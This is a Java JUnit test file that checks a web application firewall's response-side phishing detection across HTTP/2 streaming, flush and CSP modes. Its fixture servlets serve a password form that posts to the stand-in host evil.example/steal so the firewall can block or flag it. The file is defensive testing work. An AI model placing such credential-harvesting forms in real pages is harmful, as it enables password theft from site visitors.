package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Arrays;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * R7 A3 independent re-check of r6-cross F3 (WAF response side vs h2 streaming / flush / CSP) on 0.8.4.
 * Reuses the original R6 defect inputs and asserts fixed behavior.
 */
class R7CrossWafRecheckTest {

    @TempDir
    Path tempDir;

    private OwcServer server;

    public static class BigPhishTailServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            java.io.OutputStream os = resp.getOutputStream();
            byte[] prefix = "<html><body><h1>Normal page</h1>".getBytes(StandardCharsets.UTF_8);
            byte[] filler = new byte[9000];
            Arrays.fill(filler, (byte) 'a');
            os.write(prefix);
            os.write(filler); // auto-flush boundary in the old code
            os.write(("<form method=\"post\" action=\"https://evil.example/steal\">"
                    + "<input name=\"pwd\"></form></body></html>").getBytes(StandardCharsets.UTF_8));
        }
    }

    public static class OneShotPhishServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            byte[] prefix = "<html><body><h1>Normal page</h1>".getBytes(StandardCharsets.UTF_8);
            byte[] filler = new byte[9000];
            Arrays.fill(filler, (byte) 'a');
            byte[] tail = ("<form method=\"post\" action=\"https://evil.example/steal\">"
                    + "<input name=\"pwd\"></form></body></html>").getBytes(StandardCharsets.UTF_8);
            byte[] all = new byte[prefix.length + filler.length + tail.length];
            System.arraycopy(prefix, 0, all, 0, prefix.length);
            System.arraycopy(filler, 0, all, prefix.length, filler.length);
            System.arraycopy(tail, 0, all, prefix.length + filler.length, tail.length);
            resp.getOutputStream().write(all); // single write > 8192
        }
    }

    public static class SmallPhishServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write("<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
                    + "<input name=\"pwd\"></form></body></html>");
        }
    }

    /** Server-Sent-Events-ish incremental servlet: writes 2 chunks with an explicit flush and a delay. */
    public static class SlowStreamServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getOutputStream().write("chunk1\n".getBytes(StandardCharsets.UTF_8));
            resp.getOutputStream().flush();
            try {
                Thread.sleep(800);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            resp.getOutputStream().write("chunk2\n".getBytes(StandardCharsets.UTF_8));
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
            server = null;
        }
    }

    private void start(String wafJson) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": " + wafJson + " }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("bigphish", BigPhishTailServlet.class).addMapping("/bigphish");
                    ctx.addServlet("oneshotphish", OneShotPhishServlet.class).addMapping("/oneshotphish");
                    ctx.addServlet("smallphish", SmallPhishServlet.class).addMapping("/smallphish");
                    ctx.addServlet("slowstream", SlowStreamServlet.class).addMapping("/slowstream");
                })
                .start();
    }

    private static final String BLOCK_CFG = """
            { "enabled": true, "mode": "block", "anomalyThreshold": 4,
              "response": { "enabled": true, "crs": true, "phishing": true } }
            """;

    // ------------------------------------------------------------------
    // F3-a: block mode — all three phish variants must be 403 (no original body leak)
    // ------------------------------------------------------------------
    @Test
    void f3a_h2StreamingAndFlushPhishResponsesAreBlocked() throws Exception {
        start(BLOCK_CFG);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/smallphish");
            H2TestClient.Response small = client.awaitEnd(1, 5_000);
            System.out.println("[R7-F3a] small: status=" + small.status + " hdr=" + small.header("x-owc-waf"));

            client.sendGet(3, "/bigphish");
            H2TestClient.Response big = client.awaitEnd(3, 5_000);
            System.out.println("[R7-F3a] big(tail): status=" + big.status + " len=" + big.body.size()
                    + " hdr=" + big.header("x-owc-waf") + " containsBlock=" + big.bodyText().contains("blocked by OWC WAF")
                    + " containsEvil=" + big.bodyText().contains("evil.example"));

            client.sendGet(5, "/oneshotphish");
            H2TestClient.Response one = client.awaitEnd(5, 5_000);
            System.out.println("[R7-F3a] oneshot: status=" + one.status + " len=" + one.body.size()
                    + " hdr=" + one.header("x-owc-waf") + " containsBlock=" + one.bodyText().contains("blocked by OWC WAF")
                    + " containsEvil=" + one.bodyText().contains("evil.example"));

            assertThat(small.status).isEqualTo(403);
            assertThat(big.status).as("tail-hit h2 response must now be blocked (403)").isEqualTo(403);
            assertThat(big.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(big.bodyText()).contains("blocked by OWC WAF").doesNotContain("evil.example");
            assertThat(one.status).as("first-chunk phish in h2 streaming response must now be blocked (403)")
                    .isEqualTo(403);
            assertThat(one.header("x-owc-waf")).isEqualTo("blocked");
            assertThat(one.bodyText()).contains("blocked by OWC WAF").doesNotContain("evil.example");
        }
    }

    // ------------------------------------------------------------------
    // F3-b: detect mode — 200, marked detected, full body delivered
    // ------------------------------------------------------------------
    @Test
    void f3b_h2StreamingDetectModeDeliversFullBodyWithDetectedHeaders() throws Exception {
        start("""
                { "enabled": true, "mode": "detect", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": true } }
                """);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(3, "/bigphish");
            H2TestClient.Response big = client.awaitEnd(3, 5_000);
            System.out.println("[R7-F3b] big(detect): status=" + big.status + " len=" + big.body.size()
                    + " hdr=" + big.header("x-owc-waf") + " reqId=" + (big.header("x-owc-request-id") != null)
                    + " hasEvil=" + big.bodyText().contains("evil.example"));
            assertThat(big.status).isEqualTo(200);
            assertThat(big.header("x-owc-waf")).isEqualTo("detected");
            assertThat(big.header("x-owc-request-id")).isNotBlank();
            assertThat(big.bodyText()).contains("evil.example");
            assertThat(big.body.size()).isGreaterThan(9000);
        }
    }

    // ------------------------------------------------------------------
    // F3-c: CSP-only does NOT disable h2 app streaming; CSP header is present on a flushed/streaming response
    // ------------------------------------------------------------------
    @Test
    void f3c_cspOnlyKeepsStreamingAndSetsHeaderEarly() throws Exception {
        start("""
                { "enabled": true, "mode": "block",
                  "response": { "enabled": false, "csp": { "enabled": true, "reportOnly": false,
                      "policy": "default-src 'self'; frame-ancestors 'self'" } } }
                """);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/slowstream");
            // streaming should start quickly (headers arrive well before the 800ms servlet delay ends)
            long t0 = System.currentTimeMillis();
            H2TestClient.Response headers = client.awaitHeaders(1, 400);
            long tHeaders = System.currentTimeMillis() - t0;
            H2TestClient.Response full = client.awaitEnd(1, 5_000);
            System.out.println("[R7-F3c] headersAfterMs=" + tHeaders + " headers=" + (headers == null ? "null"
                    : ("status=" + headers.status + " csp=" + headers.header("content-security-policy")))
                    + " finalStatus=" + (full == null ? "null" : full.status)
                    + " body=" + (full == null ? "null" : full.bodyText().replace("\n", "|")));
            assertThat(headers).as("CSP-only must not disable h2 application streaming").isNotNull();
            assertThat(headers.status).isEqualTo(200);
            assertThat(headers.header("content-security-policy")).contains("frame-ancestors 'self'");
            assertThat(full).isNotNull();
            assertThat(full.bodyText()).contains("chunk1").contains("chunk2");
        }
    }

    // ------------------------------------------------------------------
    // F3-d (R7-CROSS-01 修复后边界): with response.enabled, 显式 flush 触发「有界前缀扫描 → 切回流式」，
    // 首块在 servlet 结束前到达；前缀扫描仍然完整（block/detect 由 f3a/f3b 覆盖）。
    // ------------------------------------------------------------------
    @Test
    void f3d_responseEnabledStreamsAfterBoundaryScan() throws Exception {
        start(BLOCK_CFG);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();
            client.sendGet(1, "/slowstream");
            long t0 = System.currentTimeMillis();
            H2TestClient.Response headers = client.awaitHeaders(1, 400);
            long tHeaders = System.currentTimeMillis() - t0;
            H2TestClient.Response full = client.awaitEnd(1, 5_000);
            System.out.println("[R7-F3d] headersWithin400ms=" + (headers != null)
                    + " elapsedMs=" + (System.currentTimeMillis() - t0)
                    + " finalStatus=" + (full == null ? "null" : full.status)
                    + " body=" + (full == null ? "null" : full.bodyText().replace("\n", "|")));
            assertThat(headers).as("R7-CROSS-01: explicit flush triggers boundary scan then resumes h2 streaming")
                    .isNotNull();
            assertThat(tHeaders).isLessThan(400L);
            assertThat(full).isNotNull();
            assertThat(full.status).isEqualTo(200);
            assertThat(full.bodyText()).contains("chunk1").contains("chunk2");
        }
    }
}
